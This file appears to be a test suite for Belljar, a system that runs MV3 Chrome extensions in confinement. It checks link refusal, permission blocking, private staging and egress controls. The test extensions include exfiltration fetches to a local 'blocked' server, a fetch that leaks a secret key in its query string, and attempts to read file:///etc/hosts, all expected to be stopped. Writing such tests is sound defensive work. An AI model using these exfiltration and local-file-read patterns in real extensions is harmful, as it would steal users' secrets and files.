import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { execFileSync } from "node:child_process";
import { once } from "node:events";
import {
  existsSync,
  linkSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import http from "node:http";
import https from "node:https";
import type net from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { ExfilAttemptEvent, RenderProfile } from "@belljar/contracts";
import { ExtensionValidationError, packZipEntries } from "@belljar/contracts/extensions";
import {
  assertSafeChromeExtraArgs,
  buildChromeArgs,
  ChromeArgRejectedError,
  isProcessAlive,
} from "../src/chrome.ts";
import { getGuardedControlBridge } from "../src/control.ts";
import { SecretVault } from "../src/egress.ts";
import {
  EXTENSION_TEMP_FORMAT,
  packExtensionDir,
  stageExtensionSource,
  sweepStaleExtensionDirs,
} from "../src/extensions.ts";
import { LocalLeaseProvider } from "../src/pool.ts";

const FLAG = "--enable-unsafe-extension-debugging";
const base = { renderProfile: { mode: "headless-new" as const }, proxyPort: 4321 };
const enc = (s: string) => new TextEncoder().encode(s);

function writeExtensionDir(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), "belljar-ext-src-"));
  for (const [rel, body] of Object.entries(files)) {
    mkdirSync(join(dir, rel, ".."), { recursive: true });
    writeFileSync(join(dir, rel), body);
  }
  return dir;
}

const stagedTempDirs = () =>
  new Set(
    readdirSync(tmpdir()).filter((n) => n.startsWith("belljar-ext-") && !n.startsWith("belljar-ext-src-")),
  );

describe("confined MV3 extensions: launch flags and staging", () => {
  test("extension debugging switch is reserved and only Belljar can enable it", () => {
    expect(() => assertSafeChromeExtraArgs([FLAG])).toThrow(ChromeArgRejectedError);
    expect(() => assertSafeChromeExtraArgs(["-ENABLE-UNSAFE-EXTENSION-DEBUGGING"])).toThrow(
      ChromeArgRejectedError,
    );
    expect(buildChromeArgs(base, "/tmp/profile")).not.toContain(FLAG);
    expect(buildChromeArgs({ ...base, enableExtensions: false }, "/tmp/profile")).not.toContain(FLAG);
    expect(buildChromeArgs({ ...base, enableExtensions: true }, "/tmp/profile")).toContain(FLAG);
  });

  test("packExtensionDir & stageExtensionSource refuse symlinks and hardlinks", () => {
    const dir = writeExtensionDir({
      "manifest.json": JSON.stringify({ manifest_version: 3, name: "x", version: "1" }),
    });
    const external = mkdtempSync(join(tmpdir(), "belljar-ext-link-"));
    try {
      const target = join(external, "outside.txt");
      writeFileSync(target, "secret");
      symlinkSync(target, join(dir, "leak.txt"));
      expect(() => packExtensionDir(dir)).toThrow("extension_symlink_refused");
      rmSync(join(dir, "leak.txt"));

      linkSync(target, join(dir, "hard.txt"));
      expect(() => packExtensionDir(dir)).toThrow("extension_hardlink_refused");

      // Symlinked and hardlinked .zip sources are refused too
      const cleanZip = packZipEntries([
        {
          path: "manifest.json",
          data: enc(JSON.stringify({ manifest_version: 3, name: "z", version: "1" })),
        },
      ]);
      const realZip = join(external, "real.zip");
      const symZip = join(external, "sym.zip");
      const hardZip = join(external, "hard.zip");
      writeFileSync(realZip, cleanZip);
      symlinkSync(realZip, symZip);
      linkSync(realZip, hardZip);
      expect(() => stageExtensionSource(symZip)).toThrow("extension_symlink_refused");
      expect(() => stageExtensionSource(hardZip)).toThrow("extension_hardlink_refused");
    } finally {
      rmSync(dir, { recursive: true, force: true });
      rmSync(external, { recursive: true, force: true });
    }
  });

  test("sweepStaleExtensionDirs removes dead-owner stamped dirs while sparing live and unstamped dirs", () => {
    const base = mkdtempSync(join(tmpdir(), "belljar-ext-sweep-"));
    try {
      const deadDir = join(base, "belljar-lease-ext-dead");
      const liveDir = join(base, "belljar-ext-live");
      const unstamped = join(base, "belljar-lease-ext-unstamped");
      for (const d of [deadDir, liveDir, unstamped]) mkdirSync(d, { mode: 0o700 });
      writeFileSync(join(deadDir, ".owner"), JSON.stringify({ format: EXTENSION_TEMP_FORMAT, pid: 999991 }));
      writeFileSync(
        join(liveDir, ".owner"),
        JSON.stringify({ format: EXTENSION_TEMP_FORMAT, pid: process.pid }),
      );
      const removed = sweepStaleExtensionDirs(base, (pid) => pid === process.pid);
      expect(removed).toBe(1);
      expect(existsSync(deadDir)).toBe(false);
      expect(existsSync(liveDir)).toBe(true);
      expect(existsSync(unstamped)).toBe(true);
    } finally {
      rmSync(base, { recursive: true, force: true });
    }
  });

  test("stageExtensionSource refuses MV2 and the proxy permission without leaving temp dirs", () => {
    const before = stagedTempDirs();
    const mv2 = writeExtensionDir({
      "manifest.json": JSON.stringify({ manifest_version: 2, name: "old", version: "1" }),
    });
    try {
      expect(() => stageExtensionSource(mv2)).toThrow(ExtensionValidationError);
    } finally {
      rmSync(mv2, { recursive: true, force: true });
    }
    const proxyZip = packZipEntries([
      {
        path: "manifest.json",
        data: enc(JSON.stringify({ manifest_version: 3, name: "p", version: "1", permissions: ["proxy"] })),
      },
    ]);
    expect(() => stageExtensionSource(proxyZip)).toThrow("blocked_permission:proxy");
    expect(stagedTempDirs()).toEqual(before);
  });

  test("staged snapshot is private (0700 dirs, 0600 files) and cleanup is idempotent", () => {
    const src = writeExtensionDir({
      "manifest.json": JSON.stringify({ manifest_version: 3, name: "ok", version: "1.2" }),
      "lib/a.js": "1",
      ".DS_Store": "junk",
    });
    try {
      const staged = stageExtensionSource(src);
      expect(staged.manifest.name).toBe("ok");
      expect(statSync(staged.dir).mode & 0o777).toBe(0o700);
      expect(statSync(join(staged.dir, "lib")).mode & 0o777).toBe(0o700);
      expect(statSync(join(staged.dir, "lib/a.js")).mode & 0o777).toBe(0o600);
      expect(readdirSync(staged.dir).sort()).toEqual(["lib", "manifest.json"]);
      staged.cleanup();
      staged.cleanup();
      expect(() => statSync(staged.dir)).toThrow();
    } finally {
      rmSync(src, { recursive: true, force: true });
    }
  });
});

describe("confined MV3 extensions: real Chrome lease", () => {
  let allowed: http.Server;
  let blocked: http.Server;
  let allowedOrigin: string;
  let blockedOrigin: string;
  const allowedHits: string[] = [];
  const blockedHits: string[] = [];

  beforeAll(async () => {
    allowed = http.createServer((req, res) => {
      allowedHits.push(req.url ?? "");
      res.writeHead(200, { "content-type": "text/html; charset=utf-8", "cache-control": "no-store" });
      res.end('<!doctype html><html><body><h1 id="title">ext-page</h1></body></html>');
    });
    blocked = http.createServer((req, res) => {
      blockedHits.push(req.url ?? "");
      res.writeHead(200, { "access-control-allow-origin": "*" });
      res.end("leaked");
    });
    for (const s of [allowed, blocked]) {
      s.listen(0, "127.0.0.1");
      await once(s, "listening");
    }
    allowedOrigin = `http://127.0.0.1:${(allowed.address() as net.AddressInfo).port}`;
    blockedOrigin = `http://127.0.0.1:${(blocked.address() as net.AddressInfo).port}`;
  });

  afterAll(async () => {
    for (const s of [allowed, blocked]) await new Promise<void>((r) => s.close(() => r()));
  });

  test("loads into a cold, isolated context; content script runs; extension egress stays confined", async () => {
    const src = writeExtensionDir({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "belljar-confined-test",
        version: "1.0.0",
        host_permissions: ["http://127.0.0.1/*"],
        background: { service_worker: "sw.js" },
        content_scripts: [{ matches: ["http://127.0.0.1/*"], js: ["content.js"] }],
      }),
      "sw.js": `fetch(${JSON.stringify(`${allowedOrigin}/sw-ping`)}).catch(() => {});
fetch(${JSON.stringify(`${blockedOrigin}/sw-exfil`)}).catch(() => {});`,
      "content.js": `document.documentElement.setAttribute("data-belljar-mv3", "confined-ok");
fetch(${JSON.stringify(`${blockedOrigin}/content-exfil`)}, { mode: "no-cors" }).catch(() => {});`,
    });
    const staged = stageExtensionSource(src);
    rmSync(src, { recursive: true, force: true });
    const renderProfile: RenderProfile = {
      mode: "headless-new",
      viewport: { width: 1280, height: 720 },
      locale: "en-US",
    };
    const provider = new LocalLeaseProvider({
      warmPoolSize: 1,
      maxConcurrent: 2,
      defaultRenderProfile: renderProfile,
    });
    let reapedPid: number | undefined;
    try {
      await provider.warmup(renderProfile, 1);
      expect(provider.warmCount).toBe(1);
      const deadline = Date.now() + 20_000;
      const pending = await provider.acquire(
        {
          principalId: "principal-ext",
          engineDigest: provider.engineInfo.digest,
          renderProfile,
          egressPolicy: { allowLoopbackOrigins: [allowedOrigin] },
          deadlineMs: deadline,
          reusePrincipalSlot: true,
          stagedExtensionDirs: [staged.dir],
        },
        "req-ext-1",
        deadline,
      );
      expect(pending.ok).toBe(true);
      if (!pending.ok) return;
      const { lease, receipt } = await provider.ready(pending);
      expect(receipt.bootMode).toBe("cold_spawn");
      expect(provider.warmCount).toBe(1);

      const control = await provider.openControl(lease, "interact");
      const nav = await control.navigate(`${allowedOrigin}/`, { waitUntil: "load" });
      expect(nav.receipt.outcome).toBe("ok");
      expect(await control.waitForSelector('[data-belljar-mv3="confined-ok"]', 5_000)).toBe(true);
      expect(
        await control.evaluateIsolated<string | null>(
          'document.documentElement.getAttribute("data-belljar-mv3")',
        ),
      ).toBe("confined-ok");

      const until = Date.now() + 5_000;
      const refusedUrls = () =>
        control
          .networkReceipts()
          .filter((r) => !r.allowed && r.url.startsWith(blockedOrigin))
          .map((r) => new URL(r.url).pathname);
      while (Date.now() < until && !(allowedHits.includes("/sw-ping") && refusedUrls().length >= 2)) {
        await new Promise((r) => setTimeout(r, 50));
      }
      expect(allowedHits).toContain("/sw-ping");
      expect(refusedUrls().sort()).toEqual(["/content-exfil", "/sw-exfil"]);
      expect(blockedHits).toEqual([]);

      const retired = await provider.end(lease.leaseId, lease.generation, "completed");
      reapedPid = retired.reapedPid;
      expect(reapedPid).toBeDefined();
    } finally {
      await provider.close();
      staged.cleanup();
    }
    await new Promise((r) => setTimeout(r, 100));
    if (reapedPid !== undefined) expect(isProcessAlive(reapedPid)).toBe(false);
    expect(provider.liveTrackedPids).toEqual([]);
    expect(() => statSync(staged.dir)).toThrow();
  }, 60_000);

  test("real Chrome: extension SW is guarded over HTTPS by readOnly & SecretVault (zero deadlock) and cannot read file://", async () => {
    const certDir = mkdtempSync(join(tmpdir(), "belljar-ext-tls-"));
    const p = (name: string) => join(certDir, name);
    execFileSync(
      "openssl",
      [
        "req",
        "-x509",
        "-newkey",
        "rsa:2048",
        "-nodes",
        "-keyout",
        p("srv.key"),
        "-out",
        p("srv.crt"),
        "-days",
        "1",
        "-subj",
        "/CN=127.0.0.1",
        "-addext",
        "subjectAltName=IP:127.0.0.1,DNS:localhost",
      ],
      { stdio: "ignore" },
    );
    const caPem = readFileSync(p("srv.crt"), "utf8");
    const httpsHits: Array<{ method: string; url: string }> = [];
    const tlsServer = https.createServer(
      { key: readFileSync(p("srv.key")), cert: readFileSync(p("srv.crt")) },
      (req, res) => {
        httpsHits.push({ method: req.method ?? "", url: req.url ?? "" });
        res.writeHead(200, { "content-type": "text/html; charset=utf-8", "cache-control": "no-store" });
        res.end("<!doctype html><html><body>ok</body></html>");
      },
    );
    tlsServer.listen(0, "127.0.0.1");
    await once(tlsServer, "listening");
    const httpsOrigin = `https://127.0.0.1:${(tlsServer.address() as net.AddressInfo).port}`;

    const vault = new SecretVault();
    const secretValue = "sk-belljar-ext-sw-top-secret-987654321";
    vault.register("API_KEY", secretValue, { allowedOrigins: ["https://other.allowed.invalid"] });
    const exfilEvents: ExfilAttemptEvent[] = [];

    const src = writeExtensionDir({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "belljar-https-confined",
        version: "1.0.0",
        permissions: ["tabs", "scripting"],
        host_permissions: ["http://*/*", "https://*/*", "*://*/*"],
        background: { service_worker: "sw.js" },
      }),
      "sw.js": `
        (async () => {
          const out = {};
          try {
            const r = await fetch(${JSON.stringify(`${httpsOrigin}/sw-get-ok`)});
            out.getOk = r.status;
          } catch (e) { out.getErr = String(e); }
          try {
            const r = await fetch(${JSON.stringify(`${httpsOrigin}/sw-post-write`)}, { method: "POST", body: "mutate=1" });
            out.postStatus = r.status;
          } catch (e) { out.postBlocked = true; }
          try {
            const r = await fetch(${JSON.stringify(`${httpsOrigin}/sw-leak?k=${secretValue}`)});
            out.leakStatus = r.status;
          } catch (e) { out.leakBlocked = true; }
          try {
            const r = await fetch("file:///etc/hosts");
            out.fileFetchOk = (await r.text()).length;
          } catch (e) { out.fileFetchBlocked = true; }
          try {
            const tab = await chrome.tabs.create({ url: "file:///etc/hosts" });
            await new Promise((r) => setTimeout(r, 250));
            const res = await chrome.scripting.executeScript({ target: { tabId: tab.id }, func: () => document.body?.innerText?.length ?? 0 });
            out.fileTabOk = res?.[0]?.result ?? -1;
          } catch (e) { out.fileTabBlocked = true; }
          await fetch(${JSON.stringify(`${httpsOrigin}/sw-report?res=`)} + encodeURIComponent(JSON.stringify(out))).catch(() => {});
        })();
      `,
    });
    const staged = stageExtensionSource(src);
    rmSync(src, { recursive: true, force: true });
    const renderProfile: RenderProfile = {
      mode: "headless-new",
      viewport: { width: 800, height: 600 },
      locale: "en-US",
    };
    const provider = new LocalLeaseProvider({
      warmPoolSize: 0,
      maxConcurrent: 2,
      defaultRenderProfile: renderProfile,
      caBundlePem: caPem,
      secretVault: vault,
      onExfilAttempt: (e) => exfilEvents.push(e),
    });
    try {
      const deadline = Date.now() + 25_000;
      const pending = await provider.acquire(
        {
          principalId: "principal-https-ext",
          engineDigest: provider.engineInfo.digest,
          renderProfile,
          egressPolicy: { allowLoopbackOrigins: [httpsOrigin], readOnly: true },
          deadlineMs: deadline,
          stagedExtensionDirs: [staged.dir],
        },
        "req-ext-https",
        deadline,
      );
      expect(pending.ok).toBe(true);
      if (!pending.ok) return;
      const { lease } = await provider.ready(pending);
      const control = await provider.openControl(lease, "interact");
      // Opening a second tab on an extension lease must not deadlock!
      const bridge = getGuardedControlBridge(control);
      expect(bridge).not.toBeNull();
      const secondTab = await bridge?.openTab(`${httpsOrigin}/tab-check`);
      expect(secondTab?.targetId).toBeTruthy();

      const until = Date.now() + 10_000;
      while (Date.now() < until && !httpsHits.some((h) => h.url.startsWith("/sw-report?"))) {
        await new Promise((r) => setTimeout(r, 50));
      }
      const reportHit = httpsHits.find((h) => h.url.startsWith("/sw-report?"));
      expect(reportHit).toBeDefined();
      const report = JSON.parse(
        decodeURIComponent((reportHit?.url ?? "").slice("/sw-report?res=".length)),
      ) as Record<string, unknown>;
      expect(report.getOk).toBe(200);
      expect(report.postBlocked).toBe(true);
      expect(report.leakBlocked).toBe(true);
      expect(report.fileFetchBlocked).toBe(true);
      expect(report.fileTabBlocked).toBe(true);
      expect(httpsHits.some((h) => h.url === "/sw-post-write")).toBe(false);
      expect(httpsHits.some((h) => h.url.startsWith("/sw-leak"))).toBe(false);
      expect(exfilEvents.length).toBeGreaterThanOrEqual(1);
      await provider.end(lease.leaseId, lease.generation, "completed");
    } finally {
      await provider.close();
      staged.cleanup();
      await new Promise<void>((r) => tlsServer.close(() => r()));
      rmSync(certDir, { recursive: true, force: true });
    }
    expect(provider.liveTrackedPids).toEqual([]);
  }, 60_000);
});
